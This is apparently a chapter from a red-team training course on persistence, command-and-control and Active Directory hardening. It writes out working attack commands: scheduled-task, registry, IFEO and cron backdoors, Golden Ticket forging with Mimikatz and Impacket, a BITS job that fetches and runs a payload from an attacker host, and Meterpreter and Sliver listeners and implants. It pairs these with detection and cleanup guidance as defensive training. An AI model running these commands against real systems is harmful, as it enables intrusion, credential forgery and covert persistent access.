---
title: "Red Team Tradecraft: Persistence, C2 Operations & Hardening"
description: "End-to-end red-team operations manual: host and AD persistence syntax (Golden/Silver Tickets, schtasks, registry, services, WMI, cron/systemd), C2 redirector architecture & OPSEC, tiered AD hardening, engagement lifecycle, and authoritative references."
chapter: 12
phase: "Red Team Operations"
difficulty: "advanced"
order: 12
tags: ["red-team", "persistence", "golden-ticket", "c2", "opsec", "hardening", "playbook"]
relatedLinks:
  - label: "Metasploit & Meterpreter Post-Exploitation"
    href: "/blog/metasploit-post-exploitation/"
  - label: "Lab Environments & Topologies"
    href: "/labs/"
---

## The End-to-End Red Team Kill Chain

Red teaming is **goal-oriented adversary emulation**—measuring how well **people, telemetry, processes, and architectural controls** withstand a realistic intrusion from external recon through objective completion and incident response.

```text
1. Scope & RoE  ──>  2. Recon & OSINT  ──>  3. Initial Access  ──>  4. Host Triage & PrivEsc
                                                                            │
8. Reporting & Cleanup  <──  7. Objectives  <──  6. AD Dominance & Persistence  <──  5. Creds & Pivoting
```

---

## 1. Host & Active Directory Persistence Mechanisms

Persistence preserves access across reboots, password resets, and routine cleanup. **Record every artifact created** so authorized teardown removes 100% of operator modifications.

### Host-Level Persistence (Windows & Linux)

| Platform | Mechanism | Event / Telemetry | Example Command |
|---|---|---|---|
| **Windows** | Scheduled Task | Windows `4698` / Sysmon `1` | `schtasks /create /tn "HealthSync" /tr "C:\Temp\agent.exe" /sc onlogon /rl highest` |
| **Windows** | Registry Run Key | Sysmon `13` (RegistryEvent) | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v Sync /d "C:\Temp\agent.exe" /f` |
| **Windows** | Windows Service | System `7045` / Security `4697` | `sc create SyncSvc binPath= "C:\Temp\agent.exe" start= auto` |
| **Windows** | WMI Event Subscription | Sysmon `19`, `20`, `21` | Fileless `__EventFilter` + `CommandLineEventConsumer` bound via `__FilterToConsumerBinding` |
| **Windows** | DLL Search-Order Hijack | Sysmon `7` (ImageLoad) | Unsigned proxy DLL dropped beside signed executable |
| **Linux** | Cron / `systemd` timer | `auditd` / `/var/log/cron` | `(crontab -l 2>/dev/null; echo "@reboot /tmp/agent") \| crontab -` |
| **Linux** | SSH `authorized_keys` | `/var/log/auth.log` | `echo "<PUBKEY>" >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys` |

### Active Directory Domain Persistence

- **Golden Ticket (forged TGT):** Encrypted using the compromised **`krbtgt`** account's AES key (preferred over RC4 `0x17` where the domain/accounts support it, to avoid encryption-downgrade signals). Allows impersonating users while the KDC still accepts a ticket encrypted with the current or previous `krbtgt` key. Remediation is to reset the `krbtgt` password **twice**, waiting longer than the configured maximum ticket lifetime (default 10 hours) between resets so the two-password history is cleared and existing tickets expire.

```cmd
# Windows (Mimikatz — lab only; AES-256 avoids noisy RC4 downgrade alerts)
kerberos::golden /user:Administrator /domain:corp.local /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES256> /ptt
```

```bash
# Linux (Impacket ticketer.py -> .ccache)
impacket-ticketer -aesKey <KRBTGT_AES256> -domain-sid <DOMAIN_SID> -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
```

- **Silver Ticket (forged TGS):** Encrypted with a target service account's long-term key (`CIFS`, `HTTP`, `MSSQL`). Never contacts the KDC, so no `4769` event appears on the Domain Controller; the ticket only works against the targeted service (and only if that service does not perform strict PAC validation that rejects the forged PAC).
- **Skeleton Key:** In-memory patch to DC `lsass.exe` adding a master password accepted alongside valid passwords. It requires very high privilege on a DC, is cleared on reboot, and is made materially harder by LSASS protections such as `RunAsPPL` and VBS/Credential Guard; it should never be used outside a fully isolated, authorized lab.
- **`AdminSDHolder` / `SDProp` Backdoor:** Granting a controlled account rights on `CN=AdminSDHolder,CN=System,...` causes `SDProp` (runs every 60 minutes by default) to re-apply the template ACL to objects flagged as protected (`adminCount = 1`), including privileged groups. This also means legitimate ACL hardening on protected objects can be overwritten by `SDProp`.
- **GPO Persistence:** Pushing an immediate scheduled task or startup script via a compromised Group Policy Object.

---

## 2. Command & Control (C2) Architecture & OPSEC

Resilient authorized red-team infrastructure isolates the Team Server behind disposable edge redirectors:

```text
Target Host ──[ HTTPS / DNS ]──> Edge Redirector (Nginx / Caddy) ──> Team Server (Private VLAN)
                                  └─ Non-matching URI / UA ────────> Benign Decoy Site
```

### Core C2 OPSEC Rules

1. **Segregate Redirectors:** Never expose the Team Server IP directly to targets. Filter strictly by URI path, User-Agent, or mTLS headers; redirect scanners and defenders to a benign site.
2. **Realistic Traffic Profiles:** Configure beacon intervals with **jitter** (e.g., `60s ± 35%`), blend headers with legitimate HTTPS egress, and avoid default framework certificates/strings.
3. **Minimize Disk Drops:** Prefer in-memory execution (BOFs, reflective loaders) over dropping raw binaries into `C:\Users\Public` or `/tmp`.
4. **Timestamped Operator Logging:** Log every source IP, command, created file, registry key, user/group modification, and credential touched to support instant Blue Team deconfliction and complete cleanup.

---

## 3. Prioritized Hardening & Blue Team Playbook

Prioritize controls that **eliminate entire attack classes**, not individual tool signatures:

| Tier | Defensive Control | Attack Class Eliminated |
|---|---|---|
| **Identity** | **Tiered Admin Model** (Tier 0/1/2) + PAWs | Reduces exposure of Tier-0 credentials to lower-tier endpoints; does not replace patching, monitoring, or least privilege |
| **Identity** | **Protected Users** + **Credential Guard** + `RunAsPPL` | Blocks NTLM authentication for Protected Users members and disables WDigest; Credential Guard isolates LSA secrets in VTL1; `RunAsPPL` restricts user-mode LSASS access. Local accounts, Microsoft accounts, service tickets, and offline/physical attacks are outside full coverage |
| **Identity** | **gMSA** (managed high-entropy, auto-rotated passwords) + unique strong human service accounts | Makes offline Kerberoasting cracking of managed service accounts impractical; restrict which hosts may retrieve gMSA passwords and audit ACLs/delegation |
| **Identity** | Rotate `krbtgt` **twice** (> maximum ticket lifetime apart, default 10 h) during IR | Invalidates forged Golden Tickets and clears the two-password history; reset does not remove malware or other persistence |
| **Network** | Require **SMB Signing**, **LDAP Signing & Channel Binding/EPA**, AD CS EPA, and disable **LLMNR/NBT-NS/mDNS/WPAD** | SMB signing blocks SMB relay/tampering (where enforced); LDAP/HTTP/AD CS relay needs its own signing, channel-binding, and EPA controls; disabling fallback name resolution reduces poisoning exposure |
| **Network** | Deploy **LAPS** + block workstation-to-workstation `445`/`5985`/`3389` | Limits horizontal reuse of local-admin passwords and workstation-to-workstation admin protocols; does not stop domain credential theft or in-scope admin paths |
| **AD Hygiene** | `ms-DS-MachineAccountQuota = 0` + monthly ACL/delegation audits + remove unneeded Print Spooler on DCs | Blocks easy machine-account creation used by noPac and some RBCD chains; existing accounts/ACLs can still permit RBCD, so audit write access on computer objects and keep coercion surfaces patched |
| **Endpoint** | HVCI + Vulnerable Driver Blocklist + **Sysmon** (`1,3,6,7,8,10,11,13,19-21`) | Blocks known vulnerable drivers and kernel code-integrity attacks; HVCI does not prevent all signed-driver or data-only exploits; forward and tune telemetry |
| **Auditing** | High-signal alerts on `4662` (replication GUIDs), `4769`/`4768` anomalies, `5136`, `7045`/`4697`, `4698`, `4886`/`4887`, `4104` | Correlates DCSync, Kerberoasting, directory/ACL changes, service/task persistence, AD CS issuance, and script activity; baseline legitimate admin behavior to reduce noise |

---

## 4. Engagement Lifecycle Checklist

1. **Pre-Engagement:** Signed authorization, explicit IP/domain scope, emergency stop contacts, and deconfliction channel.
2. **External:** Passive OSINT → DNS/CT logs → full TCP + priority UDP → web/vhost/API testing.
3. **Internal Foothold:** SMB signing → LLMNR/relay exposure → shares/GPP → password policy before spraying.
4. **Privilege Escalation:** Native token/service triage (`whoami /all`, `sudo -l`, `ss -lntp`) → targeted checks → manual verification.
5. **Domain Expansion:** BloodHound graph → ACLs/delegation/AD CS → Kerberoasting/AS-REP → `DCSync` (in scope only).
6. **Cleanup & Reporting:** Revert every persistence artifact; deliver executive summary, prioritized remediation plan, and reproducible technical evidence.

---

## 5. Mechanics, Limits & Deconfliction Notes

### Persistence artifacts and cleanup
Each persistence mechanism has a distinct storage location, trigger, privilege requirement, and event trail:

- **Windows services** require administrative rights to create and write under `HKLM\SYSTEM\CurrentControlSet\Services`; creation produces System `7045` (and Security `4697` when service creation auditing is enabled). Driver services are additionally subject to code-integrity policy, HVCI, and the vulnerable-driver blocklist.
- **Scheduled tasks** persist XML definitions under `C:\Windows\System32\Tasks` plus registry metadata. Monitor Task Scheduler operational logs, Security `4698`/`4702`, and Sysmon process creation; trigger conditions (logon, boot, idle, repetition) affect when activity appears.
- **Registry Run keys** are user- or machine-scoped and execute at logon/interactive shell start; Sysmon `13` captures the registry write if configured. WMI event subscriptions (`__EventFilter`, `CommandLineEventConsumer`, `__FilterToConsumerBinding`) live in the WMI repository and generate Sysmon `19–21`/WMI-Activity telemetry.
- **Linux persistence** commonly uses user/system crontabs, `/etc/cron.*`, systemd unit files and timers, `~/.ssh/authorized_keys`, shell profiles, or `rc.local`. Collect auditd/file-integrity/process telemetry and review startup units; container-only changes may disappear on container replacement unless the host or volume is modified.

Maintain a **cleanup manifest** as artifacts are created: host, path, registry key, service/task name, account/credential changed, and removal command. Verify teardown by re-enumerating artifacts and, where safe, rebooting to confirm removal. GPO persistence must include cleanup of links, policy settings, and SYSVOL scripts/preferences after replication.

### Kerberos forgery and directory-persistence limits
- **Golden Tickets** are accepted because the KDC decrypts the TGT with the `krbtgt` key and trusts its PAC; no password verification occurs when the ticket is presented. Forged tickets may lack corresponding `4768` AS-REQ/AS-REP activity and may use anomalous lifetimes, encryption types, or account/SID combinations, but careful operators can mimic normal ticket fields. Rotating `krbtgt` twice with sufficient delay is the definitive key-rotation step; it does not evict other persistence such as Golden Ticket-adjacent ACLs, services, or domain-controller implants.
- **Silver Tickets** require the target service account's key and work without KDC contact. Impact is bounded to services trusting that key; services that validate PAC signatures or enforce strict checks may reject forged tickets. Rotating the service account password/key invalidates them.
- **`AdminSDHolder` abuse** requires write access to the object and propagates through `SDProp`; monitoring should baseline protected-object ACLs and alert on changes to `AdminSDHolder` itself (`5136`/`4662`) rather than only endpoint artifacts.
- **Skeleton Key** and similar LSASS patches target a DC's authentication path and must survive in memory. LSASS protection (`RunAsPPL`), VBS/Credential Guard isolation, and DC tiering materially raise the bar; a reboot clears in-memory patches, but the operator's original access vector may not be gone.

### C2 infrastructure and detection realities
Redirectors exist to keep the Team Server off the target's direct path and to separate operator infrastructure from disposable egress. Filtering on URI, Host, User-Agent, or client certificate reduces casual scanning, but any internet-facing redirector can be fingerprinted by defenders or researchers; use dedicated domains/certificates, minimize default framework indicators, and rotate compromised infrastructure according to the rules of engagement.

Beaconing remains detectable through **timing statistics**, repeated destination/SNI patterns, JA3/JA4 or certificate fingerprints, payload-size distributions, DNS query patterns, and proxy/firewall flow logs. Jitter reduces simple periodicity but does not make traffic invisible. On hosts, Sysmon network/DNS/process events (`3`, `22`, `1`), firewall logs, and proxy telemetry complement network sensors; inspect TLS only where lawful and in scope. Operational logging—timestamped commands, source IPs, artifact paths, and credential use—is essential for deconfliction, safety stops, and complete cleanup. Segregate operator credentials and infrastructure from client networks, use MFA/SSH keys or equivalent controls, and never let a lab range touch unscoped production systems.

---

## 6. Persistence Engineering: Windows Deep Dive

Persistence should be **purposeful**: choose the lowest-impact, least noisy mechanism that meets the objective, record every artifact, and avoid mechanisms that survive in production after engagement close unless explicitly authorized. Modern EDR/AMSI/Sysmon detects most common methods; the value in testing is measuring whether detection/response works.

### Scheduled Tasks and Services

```cmd
:: Scheduled task variants (requires appropriate rights; SYSTEM requires admin)
schtasks /create /tn "\Microsoft\Windows\Maintenance\HealthSync" /tr "C:\ProgramData\health.exe" /sc onstart /ru SYSTEM /rl highest /f
schtasks /create /tn "UserSync" /tr "powershell -NoProfile -WindowStyle Hidden -File C:\Users\Public\sync.ps1" /sc logon /ru "<DOMAIN>\<USER>" /f
schtasks /create /tn "PeriodicCheck" /tr "cmd /c C:\ProgramData\check.cmd" /sc minute /mo 30 /f
schtasks /query /tn "\Microsoft\Windows\Maintenance\HealthSync" /v /fo LIST
schtasks /change /tn "PeriodicCheck" /disable
schtasks /delete /tn "PeriodicCheck" /f

:: Services (requires admin)
sc create HealthSvc binPath= "C:\ProgramData\health.exe" start= auto obj= LocalSystem DisplayName= "Health Service"
sc qc HealthSvc
sc start HealthSvc
sc stop HealthSvc
sc delete HealthSvc
```

**Detection:** Security `4698` (task created), `4699` (deleted), `4700` (enabled), `4702` (updated), System `7045` (service installed), `7036` (state change), Task Scheduler operational logs, Sysmon `1`/`13`, file creation. Alert on tasks/services with suspicious binary paths, SYSTEM/highest privileges, hidden PowerShell, renamed built-in task paths, and creation from Office/browser processes. Baseline legitimate software deployment tasks/services.

### Registry, Startup and COM

```cmd
:: HKCU/HKLM Run/RunOnce (user/system scope)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "SyncAgent" /t REG_SZ /d "C:\ProgramData\sync.exe" /f
reg add "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" /v "SyncAgent" /t REG_SZ /d "C:\ProgramData\sync.exe" /f
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /s

:: Startup folders
explorer "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
explorer "%ProgramData%\Microsoft\Windows\Start Menu\Programs\StartUp"

:: Winlogon shell/userinit (verify current value before lab change; mistakes break logon)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit

:: IFEO debugger (accessibility/utility backdoor; requires admin)
reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /t REG_SZ /d "C:\Windows\System32\cmd.exe" /f
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe" /v Debugger /f

:: COM hijack example: HKCU CLSID overrides HKLM/machine registration for per-user resolution
reg add "HKCU\Software\Classes\CLSID\{00000000-0000-0000-0000-000000000000}\InprocServer32" /ve /t REG_SZ /d "C:\ProgramData\component.dll" /f

:: BITS job with notify command (lab)
bitsadmin /create /download HealthJob
bitsadmin /addfile HealthJob http://<ATTACKER>/health.exe C:\ProgramData\health.exe
bitsadmin /SetNotifyCmdLine HealthJob C:\Windows\System32\cmd.exe "/c start C:\ProgramData\health.exe"
bitsadmin /resume HealthJob
bitsadmin /list /allusers
bitsadmin /cancel HealthJob
```

**Detection:** Sysmon `13` registry value set, `12` key create, `11` file writes, Autoruns diff/baseline, `reg.exe` process lineage, IFEO key changes, suspicious COM CLSID writes in HKCU, BITS jobs/events (`Microsoft-Windows-Bits-Client/Operational`), startup folder files. **Don't assume one registry key works across versions**: Windows has many persistence locations (RunOnce, policies, shell extensions, screensaver, Winlogon, LSA, print monitors, services), and each has different privilege/EDR/OS constraints. Lab-test and report only what actually executed.

### WMI, GPO, and Account Persistence

WMI event subscriptions (`__EventFilter` + `CommandLineEventConsumer` + `__FilterToConsumerBinding`) are fileless and survive reboot; they require admin and generate Sysmon `19`–`21` plus WMI-Activity logs (`5857`/`5858`/`5860`/`5861`). Enumerate in lab with:

```powershell
Get-CimInstance -Namespace root\subscription -ClassName __EventFilter
Get-CimInstance -Namespace root\subscription -ClassName CommandLineEventConsumer
Get-CimInstance -Namespace root\subscription -ClassName ActiveScriptEventConsumer
Get-CimInstance -Namespace root\subscription -ClassName __FilterToConsumerBinding
```

**GPO persistence:** if you control a GPO and have rights to link it to an OU/site/domain, you can push startup/logon scripts, scheduled tasks, registry preferences, or MSI deployments. Cleanup must remove the link, policy settings, and any SYSVOL files after replication; use `Get-GPOReport`, `Get-GPO -All`, `gpresult`, and SYSVOL diffs. Creation/modification requires Group Policy Creator Owners/Domain Admin-like rights.

**Account/domain persistence (authorized only):** adding a user to a privileged group, setting a service account password known to the operator, adding an SPN/key credential, writing `msDS-AllowedToActOnBehalfOfOtherIdentity`, or modifying `AdminSDHolder` are domain-level persistence mechanisms covered in Chapters 9–10. These are higher impact/noise and must be listed in the cleanup manifest and removed immediately after proof unless RoE explicitly authorizes durable access.

---

## 7. Persistence Engineering: Linux, Cloud & Containers

### Linux Host Persistence

```bash
# User cron and system cron directories
(crontab -l 2>/dev/null; echo "@reboot /usr/local/bin/health.sh") | crontab -
ls -la /etc/cron.d /etc/cron.daily /etc/systemd/system
cat > /etc/cron.d/health-sync <<'EOF'
*/30 * * * * root /usr/local/bin/health.sh
EOF
chmod 644 /etc/cron.d/health-sync

# systemd service/timer (root path requires root; user path under ~/.config/systemd/user)
mkdir -p ~/.config/systemd/user
cat > ~/.config/systemd/user/health.service <<'EOF'
[Unit]
Description=Health check
[Service]
ExecStart=/usr/local/bin/health.sh
Restart=always
[Install]
WantedBy=default.target
EOF
systemctl --user daemon-reload
systemctl --user enable --now health.service
systemctl --user disable --now health.service

# SSH authorized_keys (user scope, lab): preserve existing keys before appending
mkdir -p ~/.ssh && chmod 700 ~/.ssh
[ -f ~/.ssh/authorized_keys ] && cp -a ~/.ssh/authorized_keys ~/.ssh/authorized_keys.bak
echo "ssh-ed25519 AAAAC3... redteam-lab" >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys

# Shell profile / login scripts (user/system)
ls -la ~/.bashrc ~/.bash_profile ~/.profile ~/.zshrc /etc/profile /etc/profile.d
# Autostart desktop (if GUI) and git hooks
ls -la ~/.config/autostart 2>/dev/null
ls -la /path/to/repo/.git/hooks/
```

**Other Linux persistence:** `/etc/ld.so.preload`, `/etc/rc.local`, `/etc/init.d/` + runlevel links (`update-rc.d`), systemd timers, `at` jobs, PAM modules (`pam_exec`), `udev` rules, `~/.ssh/config` `LocalCommand`, `motd` scripts, web application shells/plugins, container entrypoints, `supervisor`/`init` configs, Git hooks, and kernel modules. All are visible via file integrity monitoring (`AIDE`, `Tripwire`), auditd, package verification (`rpm -Va`, `dpkg -V`), `systemctl list-unit-files`, and filesystem baselines. Avoid modifying authentication modules blindly—mistakes lock users out and are disruptive.

### Cloud & Identity Persistence

Cloud red teaming (Chapter 14) focuses on control-plane persistence that survives endpoint cleanup:

| Platform | Persistence / Access Mechanism | Detection / Cleanup |
|---|---|---|
| **AWS** | IAM access keys, new IAM users/roles, trust policy backdoors, MFA device/root key, EC2 SSH keys/user data, Lambda backdoors/triggers, SSM documents/commands, CloudFormation drift | CloudTrail `CreateAccessKey`, `CreateUser`, `AttachUserPolicy`, `UpdateAssumeRolePolicy`, `PutBucketPolicy`; IAM credential report; Access Analyzer; disable/delete artifacts promptly |
| **Azure** | Entra ID app registration secrets/certificates, service principal role assignments, OAuth consent grants, managed identity abuse, Automation runbooks, VM extensions, Key Vault access, Azure RBAC changes, Conditional Access exclusions | Entra ID audit logs, Azure Activity logs, app credential expiry/monitoring, PIM, access reviews; revoke secrets/grants and remove assignments |
| **Google Cloud** | Service account JSON keys, IAM bindings, OAuth tokens, Cloud Functions/Cloud Run triggers, GCE metadata/SSH keys, Cloud Scheduler, service account impersonation | Cloud Audit Logs `CreateServiceAccountKey`, `SetIamPolicy`, admin activity; org policy and least privilege |
| **Kubernetes** | Malicious admission webhook, DaemonSet/CronJob, ServiceAccount/token secret, clusterrolebinding, kubeconfig, container image backdoor, persistence via CI/CD credentials | API audit logs, `kubectl get validatingwebhookconfigurations`, RBAC review, admission controller monitoring; remove resources and rotate tokens |
| **Containers** | Modified image layers, volume mounts, entrypoint scripts, cron inside container, hostPath escape | Image signing/scanning, immutable containers, runtime detection; replace container and rebuild from trusted image |

**Cloud hygiene:** use short-lived federated credentials/workload identity instead of long-lived keys, enforce MFA and Conditional Access, monitor app credential additions, and rotate/revoke all suspected credentials after an engagement. Scope all cloud testing to approved subscriptions/projects/accounts and do not exfiltrate real customer data.

---

## 8. C2 Frameworks & Command Reference

C2 frameworks are **authorized adversary-emulation infrastructure**; use them only in labs/engagements with explicit authorization. Prefer open-source frameworks with auditable code and documented behavior, and keep operator/Team Server access isolated.

### Metasploit / Meterpreter

```text
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST <ATTACKER_IP>
set LPORT 443
set ExitOnSession false
exploit -j
sessions -l
sessions -i 1
# Meterpreter
getuid
sysinfo
getprivs
getsystem
hashdump
shell
background
# Pivoting
use auxiliary/server/socks_proxy
set VERSION 5
set SRVPORT 1080
run -j
route add 10.0.0.0/24 1
portfwd add -l 3389 -p 3389 -r 10.0.0.5
# Cleanup
sessions -K
jobs -K
```

**OPSEC:** Meterpreter is heavily signatured; default payloads/handlers are useful for lab validation and detection testing, not stealth. Clear logs/artifacts explicitly, control session timeouts, avoid `getsystem`/`hashdump` unless in scope, and verify handler TLS certificate setup.

### Sliver (Open-Source C2)

Official docs: `https://sliver.sh/docs`. Common verified workflow (check current version syntax):

```bash
# Server (dedicated authorized host/container)
sliver-server
# Inside sliver console: start listener
sliver > mtls --lport 8888
sliver > https --lport 443 --domain cdn.example.test --cert /path/cert.pem --key /path/key.pem
# Listener management
sliver > jobs
sliver > jobs --kill <job-id>
sliver > generate --mtls cdn.example.test:8888 --os windows --arch amd64 --save /tmp/session.exe
sliver > generate --http cdn.example.test:80 --os linux --arch amd64 --save /tmp/implant
# Sessions and beacons
sliver > sessions
sliver > beacons
sliver > use <session-id>
sliver > info
sliver > whoami
sliver > ps
sliver > ls
sliver > pwd
sliver > upload /local/file /remote/path
sliver > download /remote/file
sliver > execute cmd.exe /c whoami
sliver > shell
# Pivoting/proxying
sliver > socks5 add
sliver > portfwd add --remote 10.10.10.10:22
sliver > pivots tcp --bind 0.0.0.0:8080
```

Sliver supports mTLS, WireGuard, HTTP/HTTPS, DNS, and named-pipe C2 transports, staged/stageless builds, implants/beacons, and in-memory extensions (Armory/Bofs). Use unique per-engagement certificates/keys and domains; verify commands with `help` because Sliver command flags evolve. Detection: unusual mTLS/HTTP beacons, default Sliver TLS/profile indicators if uncustomized, process lineage, implant files, and network flow patterns.

### Mythic (Docker-Based C2)

Mythic 4.x is deployed via Docker Compose and managed through `mythic-cli` (see official docs for supported OS/install workflow; do not run third-party install scripts on production hosts). Typical operational tasks:

```bash
# After official Docker installation per docs:
# clone repository, configure .env, start/status/stop stack via mythic-cli
./mythic-cli start
./mythic-cli status
./mythic-cli stop
# Manage C2 profiles/payload types/payloads via mythic-cli or web UI (see `mythic-cli --help` and docs)
./mythic-cli --help
```

Mythic provides a web UI/API, payload type and C2 profile plugins, agents with tasking/translation containers, and Docker-isolated components. Keep Docker socket/registry access restricted, use TLS and authentication, and update/patch plugins; default profiles and payloads are detectable and should be tuned for authorized testing.

### Cobalt Strike (Commercial) & General C2 Concepts

Cobalt Strike uses a Team Server + client (`aggressor`) with Malleable C2 profiles, HTTP(S)/DNS/SMB/TCP listeners, and Beacon payloads. Typical workflows include `sleep`/`jitter`, `shell`, `powershell`, `execute-assembly`, `upload`/`download`, `socks`, `portfwd`/`rportfwd`, and BOF loading; exact syntax varies by version—use `help`. Commercial licenses/authorization are required. Detection by defenders focuses less on default strings (if customized) and more on beacon timing/jitter statistics, TLS fingerprints/certificates, URI patterns, process lineage, memory indicators, and remote access behavior. Do not test against systems you do not own or have written permission to assess.

---

## 9. C2 Infrastructure, Redirectors & Operational Security

### Redirector Architecture

```text
Target
  │  HTTPS / DNS (only approved domains/IPs)
  ▼
Edge Redirector(s)         <- public IPs, TLS certs, nginx/Caddy/cloud LB
  │  filtered by Host/URI/mTLS/UA; decoy otherwise
  ▼
Team Server (private)      <- restricted source IP/firewall, MFA/SSH tunnel, no direct internet
  ├── C2 listeners (HTTPS/mTLS/DNS/SMB)
  ├── logging / loot storage (encrypted)
  └── operator access only via VPN/allow-list/jump host
```

Minimal Nginx reverse-proxy redirector concept (lab; tune per C2 profile):

```nginx
server {
    listen 443 ssl http2;
    server_name cdn.example.test;
    ssl_certificate     /etc/letsencrypt/live/cdn.example.test/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/cdn.example.test/privkey.pem;
    access_log /var/log/nginx/redir.log;

    location /api/v1/ {
        proxy_pass https://10.10.10.50:443;
        proxy_ssl_server_name on;
        proxy_set_header Host cdn.example.test;
        proxy_set_header X-Forwarded-For $remote_addr;
    }
    location / {
        return 302 https://www.example.com/;
    }
}
```

**Infrastructure OPSEC:**

- **Isolation:** Team Server only accepts connections from redirectors/operator VPN; never expose admin ports or databases publicly. Use separate cloud accounts/projects and infrastructure from client environments unless explicitly allowed.
- **TLS:** Use valid certificates from a trusted public CA for public HTTPS listeners; avoid self-signed/default framework certs. Protect private keys; rotate on compromise. mTLS client certificates add authentication but add client artifact indicators.
- **Domain/categorization:** Register dedicated domains and set up mail/DNS records consistent with intended use; avoid using client domains or personal accounts. Reputation/categorization systems may block new domains; ensure RoE permits domain registration and list domains in deconfliction.
- **Redirector behavior:** Non-matching paths/UA/Host should serve benign content or redirect to a decoy site; monitor logs for scanners/blue-team probes and rotate/disable redirectors if burned. Keep decoy content safe and same-purpose.
- **Persistence/kill dates:** Configure listener/beacon expiry or kill dates and infrastructure teardown after engagement. Keep a complete inventory of domains, IPs, certs, firewall rules, DNS records, and C2 profiles.
- **Payload/host OPSEC:** Avoid default tool names, paths, mutexes, user agents, and ports. Minimize disk writes, log every action, use encrypted storage for exfil, and respect data handling rules. Remember Windows Defender/EDR may upload suspicious samples to cloud; don't use sensitive client data in payloads.
- **Operator security:** Separate operator identity from personal accounts; hardware keys/MFA for C2/VPN/cloud; least-privilege infrastructure tokens; encrypted laptops; screen lock; no client data in personal chat/email. Follow rules for emergency stop and deconfliction.

### C2 Detection's Perspective (Why OPSEC Matters)

Defenders can detect C2 through:

- **Network metadata:** regular intervals/jitter, long-lived connections, unusual SNI/domain age, JA3/JA4/TLS fingerprints, certificate issuers/serial patterns, payload size distributions, DNS query patterns (DGA, long labels, TXT/NULL), and proxy logs for non-browser user agents.
- **Host telemetry:** process creating/loading network modules, suspicious parent/child lineage, process injection/memory indicators, scheduled task/service persistence, registry changes, credential access, and unusual binary paths.
- **Behavioral correlation:** host authenticates laterally then beacons outbound; user logs in from impossible location; new domain contacted by server; repeated DNS lookups for C2 domains.
- **Detection should not rely solely on hashes/default signatures**; build behavioral/timing/telemetry analytics, threat intel, and egress allow-listing. Keep C2 infrastructure inventory for deconfliction and emergency shutdown.

---

## 10. Objective Execution, Data Handling & Cleanup

### Objective Planning

Map every objective to a verifiable **proof of access** that is safe and within RoE:

- Read a non-sensitive marker file on a target system/database and record hash/path/timestamp.
- Demonstrate domain/tenant admin capability without destructive changes (e.g., read configuration, enumerate controls, capture screenshot if approved).
- Access approved crown-jewel data set in a sandbox/test environment; never exfiltrate production customer records unless explicitly authorized with data minimization.

### Collection & Exfiltration Discipline

- Classify data before collecting; avoid secrets not needed for proof, personal data, and production customer records.
- Prefer encrypted transfers over approved channels; record source/destination, transfer tool, timestamp, byte count, and SHA-256. Use chunking/throttling only within RoE and avoid impacting availability.
- Store engagement loot encrypted at rest with access restricted to need-to-know; delete after report retention period. Do not upload client data to public sandboxes/virus scanners (Defender cloud sample submission may transmit files—avoid malware containing sensitive data).
- Keep a **hash/inventory manifest** for files transferred, created, or modified on targets to verify cleanup and chain of custody.

### Cleanup & Deconfliction

1. Remove persistence artifacts (tasks, services, registry keys, WMI subscriptions, cron/systemd units, SSH keys, web shells, cloud keys/apps/roles, Kubernetes objects) in reverse order of creation.
2. Delete staged binaries, archives, logs, temp files, and credentials created by operators; restore modified configurations (service binPath, ACLs, templates, ADCS settings, RBCD/key credentials) from backups/saved state.
3. Revoke credentials/tickets/certificates/sessions used; rotate compromised accounts per RoE; confirm with client blue team before final destructive cleanup if required.
4. Verify using independent enumeration (not only the removal command) and snapshots/reboots where safe.
5. Provide deconfliction log of all IPs/domains, accounts, timestamps, and artifacts for blue team correlation; participate in hotwash and report lessons learned.

---

## 11. C2 & Persistence Lab Exercises

1. In an isolated Windows VM, create, observe, and remove a scheduled task, Run key, service, and WMI event subscription; map each to Sysmon/Windows events.
2. On Linux, configure user/systemd/cron/SSH-key persistence; detect each with auditd/file-integrity baseline; clean up and verify.
3. Deploy Sliver + an Nginx HTTPS redirector in a lab; generate an implant, observe beacon traffic in proxy/DNS logs, add SOCKS/portfwd, and document indicators.
4. Review a Cobalt Strike/Mythic lab profile/TLS setup; compare default vs customized observable network/host indicators. Never use against systems without authorization.
5. Build a cleanup manifest template and rehearse full teardown after a multiphase lab chain, including credentials, artifacts, and infrastructure.
6. Map every lab action to ATT&CK and write detection queries/response playbook for at least three persistence/C2 scenarios.

---

## References

- Microsoft Learn — [Securing Privileged Access (Tier Model & PAWs)](https://learn.microsoft.com/en-us/security/privileged-access-workstations/privileged-access-access-model)
- Microsoft Learn — [Resetting the `krbtgt` Account Password](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-the-krbtgt-password)
- Microsoft Learn — [Protected Users Security Group](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- Microsoft Learn — [Credential Guard Overview](https://learn.microsoft.com/en-us/windows/security/identity-protection/credential-guard/)
- Microsoft Learn — [SMB Signing Overview](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-signing)
- MITRE ATT&CK — [T1558.001: Golden Ticket](https://attack.mitre.org/techniques/T1558/001/), [T1053.005: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/), [T1090.002: External Proxy / Redirectors](https://attack.mitre.org/techniques/T1090/002/)
- Sliver — [Official Documentation](https://sliver.sh/docs) & [GitHub](https://github.com/BishopFox/sliver)
- Mythic — [Official Documentation](https://docs.mythic-c2.net/) & [GitHub](https://github.com/its-a-feature/Mythic)
